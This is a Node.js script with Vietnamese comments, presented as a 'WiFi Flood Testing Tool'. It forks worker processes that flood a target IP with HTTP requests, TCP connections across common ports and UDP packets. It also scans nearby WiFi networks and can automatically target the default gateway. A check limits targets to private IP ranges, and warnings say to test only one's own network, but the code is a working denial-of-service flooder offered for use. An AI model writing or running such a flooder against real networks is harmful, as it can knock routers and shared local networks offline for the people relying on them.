#!/usr/bin/env node

const cluster = require('cluster');
const fs = require('fs');
const os = require('os');
const { exec } = require('child_process');
const https = require('https');
const http = require('http');
const net = require('net');
const dgram = require('dgram');
const gradient = require('gradient-string');

// Cấu hình an toàn - chỉ cho phép test mạng nội bộ
const ALLOWED_PRIVATE_RANGES = [
    { start: '192.168.0.0', end: '192.168.255.255' },
    { start: '172.16.0.0', end: '172.31.255.255' },
    { start: '10.0.0.0', end: '10.255.255.255' },
    { start: '127.0.0.1', end: '127.0.0.1' }
];

// Kiểm tra xem IP có phải là mạng nội bộ không
function isPrivateIP(ip) {
    const ipToNum = (ip) => {
        return ip.split('.').reduce((acc, octet) => (acc << 8) + parseInt(octet), 0) >>> 0;
    };
    
    const targetNum = ipToNum(ip);
    
    return ALLOWED_PRIVATE_RANGES.some(range => {
        const startNum = ipToNum(range.start);
        const endNum = ipToNum(range.end);
        return targetNum >= startNum && targetNum <= endNum;
    });
}

// Lấy thông tin WiFi từ hệ thống
async function getWiFiInfo() {
    return new Promise((resolve) => {
        const platform = os.platform();
        let command = '';
        
        if (platform === 'win32') {
            command = 'netsh wlan show interfaces';
        } else if (platform === 'darwin') {
            command = '/System/Library/PrivateFrameworks/Apple80211.framework/Versions/Current/Resources/airport -I';
        } else {
            command = 'iwconfig 2>/dev/null || nmcli dev wifi';
        }
        
        exec(command, (error, stdout) => {
            if (error) {
                resolve({ connected: false, ssid: null, quality: null });
                return;
            }
            
            let ssid = null;
            let quality = null;
            
            if (platform === 'win32') {
                const ssidMatch = stdout.match(/SSID\s*:\s*(.+)/i);
                const signalMatch = stdout.match(/Signal\s*:\s*(\d+)%/i);
                ssid = ssidMatch ? ssidMatch[1].trim() : null;
                quality = signalMatch ? parseInt(signalMatch[1]) : null;
            } else if (platform === 'darwin') {
                const ssidMatch = stdout.match(/\s+SSID:\s*(.+)/);
                const rssiMatch = stdout.match(/\s+agrCtlRSSI:\s*(-?\d+)/);
                ssid = ssidMatch ? ssidMatch[1].trim() : null;
                quality = rssiMatch ? Math.max(0, Math.min(100, (parseInt(rssiMatch[1]) + 100) * 2)) : null;
            } else {
                const ssidMatch = stdout.match(/ESSID:"(.+?)"/);
                ssid = ssidMatch ? ssidMatch[1] : null;
                quality = 50; // Giá trị mặc định cho Linux
            }
            
            resolve({
                connected: !!ssid,
                ssid: ssid,
                quality: quality
            });
        });
    });
}

// Quét mạng WiFi xung quanh
async function scanWiFiNetworks() {
    return new Promise((resolve) => {
        const platform = os.platform();
        let command = '';
        
        if (platform === 'win32') {
            command = 'netsh wlan show profiles';
        } else if (platform === 'darwin') {
            command = '/System/Library/PrivateFrameworks/Apple80211.framework/Versions/Current/Resources/airport -s';
        } else {
            command = 'nmcli dev wifi list 2>/dev/null || iwlist scan 2>/dev/null';
        }
        
        exec(command, (error, stdout) => {
            if (error) {
                resolve([]);
                return;
            }
            
            const networks = [];
            const lines = stdout.split('\n');
            
            lines.forEach(line => {
                if (platform === 'win32') {
                    const match = line.match(/All User Profile\s*:\s*(.+)/);
                    if (match) {
                        networks.push({ ssid: match[1].trim(), signal: 'Unknown' });
                    }
                } else {
                    // Cố gắng parse SSID từ output
                    const ssidMatch = line.match(/(\w+[\w\-\s]*)/);
                    if (ssidMatch && ssidMatch[1].length > 2) {
                        networks.push({ ssid: ssidMatch[1].trim(), signal: 'Detected' });
                    }
                }
            });
            
            resolve(networks.slice(0, 10)); // Giới hạn 10 mạng
        });
    });
}

// Lấy gateway router (thường là mục tiêu test)
async function getDefaultGateway() {
    return new Promise((resolve) => {
        const platform = os.platform();
        let command = '';
        
        if (platform === 'win32') {
            command = 'ipconfig | findstr /i "Default Gateway"';
        } else {
            command = 'ip route | grep default || route -n | grep UG';
        }
        
        exec(command, (error, stdout) => {
            if (error) {
                resolve('192.168.1.1'); // Fallback phổ biến
                return;
            }
            
            let gateway = null;
            const lines = stdout.split('\n');
            
            for (const line of lines) {
                const ipMatch = line.match(/(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})/);
                if (ipMatch) {
                    gateway = ipMatch[1];
                    break;
                }
            }
            
            resolve(gateway || '192.168.1.1');
        });
    });
}

if (cluster.isMaster) {
    const args = process.argv.slice(2);
    
    console.clear();
    console.log(gradient.rainbow('🏠 WiFi Flood Testing Tool - Chỉ dành cho mạng nội bộ'));
    console.log(gradient.rainbow('⚠️  CHỈ SỬ DỤNG ĐỂ TEST MẠNG WIFI CỦA BẠN - KHÔNG SỬ DỤNG CHO MẠNG CÔNG CỘNG'));
    console.log(gradient.rainbow('================================================================================\n'));

    if (args.includes('--help') || args.includes('-h')) {
        console.log(gradient.rainbow('📖 Cách sử dụng:'));
        console.log(gradient.rainbow('  node wifi-flood-test.js [target_ip] [packets_per_second] [duration_seconds] [workers]'));
        console.log(gradient.rainbow('  node wifi-flood-test.js --scan           # Quét mạng WiFi'));
        console.log(gradient.rainbow('  node wifi-flood-test.js --gateway        # Test gateway tự động'));
        console.log(gradient.rainbow('  node wifi-flood-test.js --info           # Thông tin WiFi hiện tại'));
        console.log(gradient.rainbow('\n📝 Ví dụ:'));
        console.log(gradient.rainbow('  node wifi-flood-test.js 192.168.1.1 100 30 4'));
        console.log(gradient.rainbow('  node wifi-flood-test.js --gateway'));
        process.exit(0);
    }

    if (args.includes('--scan')) {
        (async () => {
            console.log(gradient.rainbow('🔍 Đang quét mạng WiFi xung quanh...'));
            const networks = await scanWiFiNetworks();
            
            if (networks.length === 0) {
                console.log(gradient.rainbow('❌ Không tìm thấy mạng WiFi nào hoặc không có quyền quét'));
            } else {
                console.log(gradient.rainbow('📶 Các mạng WiFi được phát hiện:'));
                networks.forEach((network, index) => {
                    console.log(gradient.rainbow(`  ${index + 1}. ${network.ssid} (${network.signal})`));
                });
            }
        })();
        return;
    }

    if (args.includes('--info')) {
        (async () => {
            console.log(gradient.rainbow('📊 Đang lấy thông tin WiFi hiện tại...'));
            const wifiInfo = await getWiFiInfo();
            
            if (wifiInfo.connected) {
                console.log(gradient.rainbow(`📶 Đã kết nối WiFi: ${wifiInfo.ssid}`));
                if (wifiInfo.quality !== null) {
                    console.log(gradient.rainbow(`💪 Chất lượng tín hiệu: ${wifiInfo.quality}%`));
                }
            } else {
                console.log(gradient.rainbow('❌ Không kết nối WiFi hoặc không thể lấy thông tin'));
            }
            
            const gateway = await getDefaultGateway();
            console.log(gradient.rainbow(`🚪 Gateway mặc định: ${gateway}`));
        })();
        return;
    }

    if (args.includes('--gateway')) {
        (async () => {
            console.log(gradient.rainbow('🚪 Đang lấy thông tin gateway để test...'));
            const gateway = await getDefaultGateway();
            const wifiInfo = await getWiFiInfo();
            
            console.log(gradient.rainbow(`📶 WiFi hiện tại: ${wifiInfo.ssid || 'Không xác định'}`));
            console.log(gradient.rainbow(`🎯 Gateway target: ${gateway}`));
            
            if (!isPrivateIP(gateway)) {
                console.log(gradient.rainbow('❌ CẢNH BÁO: Gateway không phải là IP nội bộ! Dừng để an toàn.'));
                process.exit(1);
            }
            
            console.log(gradient.rainbow('🚀 Bắt đầu test với cấu hình mặc định...'));
            
            // Tự động chạy test với cấu hình an toàn
            startWiFiFloodTest(gateway, 50, 30, 2);
        })();
        return;
    }

    const [targetIp, packetsPerSec, duration, workers] = args;

    if (!targetIp || !packetsPerSec || !duration || !workers) {
        console.log(gradient.rainbow('❌ Thiếu tham số! Sử dụng --help để xem hướng dẫn'));
        process.exit(1);
    }

    // Kiểm tra an toàn
    if (!isPrivateIP(targetIp)) {
        console.log(gradient.rainbow('❌ CẢNH BÁO: IP target không phải là mạng nội bộ!'));
        console.log(gradient.rainbow('   Tool này chỉ được phép test mạng nội bộ (192.168.x.x, 10.x.x.x, 172.16-31.x.x)'));
        console.log(gradient.rainbow('   Điều này nhằm ngăn chặn việc sử dụng sai mục đích.'));
        process.exit(1);
    }

    startWiFiFloodTest(targetIp, parseInt(packetsPerSec), parseInt(duration), parseInt(workers));

    async function startWiFiFloodTest(target, pps, duration, numWorkers) {
        console.log(gradient.rainbow('🔧 Cấu hình WiFi Flood Test:'));
        console.log(gradient.rainbow(`   🎯 Target IP: ${target}`));
        console.log(gradient.rainbow(`   📊 Packets/sec: ${pps}`));
        console.log(gradient.rainbow(`   ⏱️  Duration: ${duration}s`));
        console.log(gradient.rainbow(`   👥 Workers: ${numWorkers}`));
        console.log(gradient.rainbow(`   🌐 Total packets: ${pps * duration}`));

        const wifiInfo = await getWiFiInfo();
        if (wifiInfo.connected) {
            console.log(gradient.rainbow(`   📶 WiFi: ${wifiInfo.ssid} (${wifiInfo.quality || 'Unknown'}%)`));
        }

        console.log(gradient.rainbow('\n⚠️  NHẮC NHỞ: Chỉ test mạng của bạn, không sử dụng cho mạng công cộng!\n'));

        let totalSent = 0;
        let workers = [];

        // Tạo workers
        for (let i = 0; i < numWorkers; i++) {
            const worker = cluster.fork();
            
            worker.on('message', (data) => {
                if (data.type === 'packet_sent') {
                    totalSent++;
                }
            });

            worker.send({
                type: 'start_flood',
                config: {
                    target: target,
                    packetsPerSec: Math.floor(pps / numWorkers),
                    workerId: i + 1
                }
            });

            workers.push(worker);
        }

        // Hiển thị thống kê
        const startTime = Date.now();
        const statsInterval = setInterval(() => {
            const elapsed = Math.floor((Date.now() - startTime) / 1000);
            const remaining = Math.max(0, duration - elapsed);
            const ppsActual = elapsed > 0 ? Math.floor(totalSent / elapsed) : 0;
            
            console.log(gradient.rainbow(
                `📊 Elapsed: ${elapsed}s | Remaining: ${remaining}s | Sent: ${totalSent} | PPS: ${ppsActual}`
            ));
        }, 1000);

        // Dừng sau thời gian quy định
        setTimeout(() => {
            clearInterval(statsInterval);
            workers.forEach(worker => worker.kill());
            
            console.log(gradient.rainbow('\n✅ WiFi Flood Test hoàn thành!'));
            console.log(gradient.rainbow(`📊 Tổng packets đã gửi: ${totalSent}`));
            console.log(gradient.rainbow(`⚡ Packets/giây trung bình: ${Math.floor(totalSent / duration)}`));
            
            process.exit(0);
        }, duration * 1000);
    }

} else {
    // Worker process
    let config = null;
    let isRunning = false;

    process.on('message', (message) => {
        if (message.type === 'start_flood') {
            config = message.config;
            startFloodWorker();
        }
    });

    async function startFloodWorker() {
        if (isRunning) return;
        isRunning = true;

        const { target, packetsPerSec, workerId } = config;
        const delayMs = Math.max(1, Math.floor(1000 / packetsPerSec));

        console.log(gradient.rainbow(`🔥 Worker ${workerId} bắt đầu flood ${target} (${packetsPerSec} pps)`));

        while (isRunning) {
            try {
                // Gửi HTTP request
                await sendHTTPFlood(target);
                
                // Gửi TCP SYN flood
                await sendTCPFlood(target);
                
                // Gửi UDP flood
                await sendUDPFlood(target);

                process.send({ type: 'packet_sent' });
                
                if (delayMs > 0) {
                    await sleep(delayMs);
                }
            } catch (error) {
                // Tiếp tục ngay cả khi có lỗi
                await sleep(10);
            }
        }
    }

    function sleep(ms) {
        return new Promise(resolve => setTimeout(resolve, ms));
    }

    // HTTP Flood
    function sendHTTPFlood(target) {
        return new Promise((resolve) => {
            const options = {
                hostname: target,
                port: 80,
                path: '/',
                method: Math.random() > 0.5 ? 'GET' : 'POST',
                headers: {
                    'User-Agent': getRandomUserAgent(),
                    'Connection': 'close',
                    'Cache-Control': 'no-cache'
                },
                timeout: 1000
            };

            const req = http.request(options, (res) => {
                res.resume();
                resolve();
            });

            req.on('error', () => resolve());
            req.on('timeout', () => {
                req.destroy();
                resolve();
            });

            if (options.method === 'POST') {
                req.write('test=data&flood=wifi');
            }
            req.end();
        });
    }

    // TCP SYN Flood
    function sendTCPFlood(target) {
        return new Promise((resolve) => {
            const ports = [80, 443, 22, 21, 25, 53, 8080];
            const port = ports[Math.floor(Math.random() * ports.length)];
            
            const socket = new net.Socket();
            socket.setTimeout(1000);
            
            socket.connect(port, target, () => {
                socket.destroy();
                resolve();
            });
            
            socket.on('error', () => resolve());
            socket.on('timeout', () => {
                socket.destroy();
                resolve();
            });
        });
    }

    // UDP Flood
    function sendUDPFlood(target) {
        return new Promise((resolve) => {
            const client = dgram.createSocket('udp4');
            const message = Buffer.from('WiFi Flood Test Data: ' + Math.random().toString(36));
            const ports = [53, 123, 161, 1900];
            const port = ports[Math.floor(Math.random() * ports.length)];
            
            client.send(message, 0, message.length, port, target, () => {
                client.close();
                resolve();
            });
            
            setTimeout(() => {
                client.close();
                resolve();
            }, 1000);
        });
    }

    function getRandomUserAgent() {
        const userAgents = [
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36',
            'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36',
            'WiFi-Test-Tool/1.0'
        ];
        return userAgents[Math.floor(Math.random() * userAgents.length)];
    }
}